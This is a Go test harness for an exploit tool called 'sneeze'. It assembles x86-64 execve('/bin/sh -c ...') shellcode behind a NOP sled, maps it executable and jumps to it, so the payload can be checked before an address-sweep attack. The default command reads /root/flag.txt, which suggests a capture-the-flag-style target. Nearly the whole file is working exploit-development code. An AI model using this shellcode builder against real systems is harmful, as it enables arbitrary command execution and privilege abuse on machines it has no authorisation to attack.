// sctest runs the sneeze `sc` payload locally: it maps the sled plus shellcode
// read-execute-write and jumps into it, so the payload can be proven good before
// blaming the address sweep for a miss.
package main

import (
	"bytes"
	"flag"
	"fmt"
	"os"
	"os/exec"
	"syscall"
	"unsafe"
)

func jump(target uintptr)

func addrOf(b []byte) uintptr { return uintptr(unsafe.Pointer(&b[0])) }

// buildSC returns the sled plus shellcode plus its strings: the same body sneeze
// sends in `sc` mode, laid out so the code finds its strings RIP-relative.
func buildSC(cmd string, from int) []byte {
	var sc []byte
	type lea struct {
		at  int
		off int
	}
	var leas []lea
	addLea := func(off int) {
		sc = append(sc, 0x48, 0x8d, 0x05, 0, 0, 0, 0)
		leas = append(leas, lea{at: len(sc) - 4, off: off})
		sc = append(sc, 0x50) // push rax
	}
	data := []byte{}
	addStr := func(s string) int {
		off := len(data)
		data = append(data, s...)
		data = append(data, 0)
		return off
	}
	sc = append(sc, 0x31, 0xc0, 0x50) // xor eax,eax; push rax (argv/envp NULL)
	offCmd := addStr(cmd)
	addLea(offCmd)
	offC := addStr("-c")
	addLea(offC)
	offSh := addStr("/bin/sh")
	addLea(offSh)
	sc = append(sc, 0x48, 0x89, 0xe6) // mov rsi,rsp (argv)
	// execve's first argument is the path *string*, not the argv array, so rdi
	// has to point at "/bin/sh" itself rather than at argv[0].
	sc = append(sc, 0x48, 0x8d, 0x3d, 0, 0, 0, 0) // lea rdi,[rip+offSh]
	leas = append(leas, lea{at: len(sc) - 4, off: offSh})
	sc = append(sc, 0x48, 0x31, 0xd2) // xor rdx,rdx
	sc = append(sc, 0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x00)
	sc = append(sc, 0x0f, 0x05) // syscall
	for _, l := range leas {
		disp := int32(len(sc) + l.off - (l.at + 4))
		sc[l.at] = byte(disp)
		sc[l.at+1] = byte(disp >> 8)
		sc[l.at+2] = byte(disp >> 16)
		sc[l.at+3] = byte(disp >> 24)
	}
	payload := append(append([]byte{}, sc...), data...)
	if from <= len(payload) {
		fmt.Printf("from %d too small for a %d byte payload\n", from, len(payload))
		os.Exit(1)
	}
	return append(bytes.Repeat([]byte{0x90}, from-len(payload)), payload...)
}

func main() {
	from := flag.Int("from", 1024, "payload size, as sneeze -from")
	land := flag.Int("land", -1, "offset in the body to jump to; -1 = first NOP of the sled")
	cmd := flag.String("cmd", "cat /root/flag.txt > /app/data/fc.txt", "command for sh -c")
	out := flag.String("out", "", "file to read back after the shell exits")
	front := flag.Bool("front", false, "front-sled layout, as sneeze rep3: sled, payload, then a repeated candidate")
	sledn := flag.Int("sledn", 64, "sled length in the front-sled layout")
	flag.Parse()

	var body []byte
	if *front {
		// rep3 sends the sled first so the candidate can point back at it.
		sc := buildSC(*cmd, *sledn)
		body = append([]byte{}, sc...)
		for len(body) < *from {
			body = append(body, 0x41, 0x42, 0x43, 0x44, 0x45, 0x46, 0x47, 0x48)
		}
	} else {
		body = buildSC(*cmd, *from)
	}
	mem, err := syscall.Mmap(-1, 0, len(body),
		syscall.PROT_READ|syscall.PROT_WRITE|syscall.PROT_EXEC,
		syscall.MAP_PRIVATE|syscall.MAP_ANONYMOUS)
	if err != nil {
		fmt.Println("mmap:", err)
		os.Exit(1)
	}
	copy(mem, body)
	at := *land
	if at < 0 {
		at = 0
	}
	fmt.Printf("body=%d bytes, entry at +%#x (addr %#x)\n", len(body), at, addrOf(mem)+uintptr(at))
	// The shell's exit returns to whatever the shellcode left on the stack, so
	// the parent can die before reading the file back: have a child print it
	// while the parent is still inside the shell.
	if *out != "" {
		c := exec.Command("sh", "-c", "sleep 1; echo OUT=[$(cat "+*out+" 2>&1)]")
		c.Stdout = os.Stdout
		c.Stderr = os.Stderr
		if e := c.Start(); e != nil {
			fmt.Println("reader:", e)
		}
	}
	jump(addrOf(mem) + uintptr(at))
}
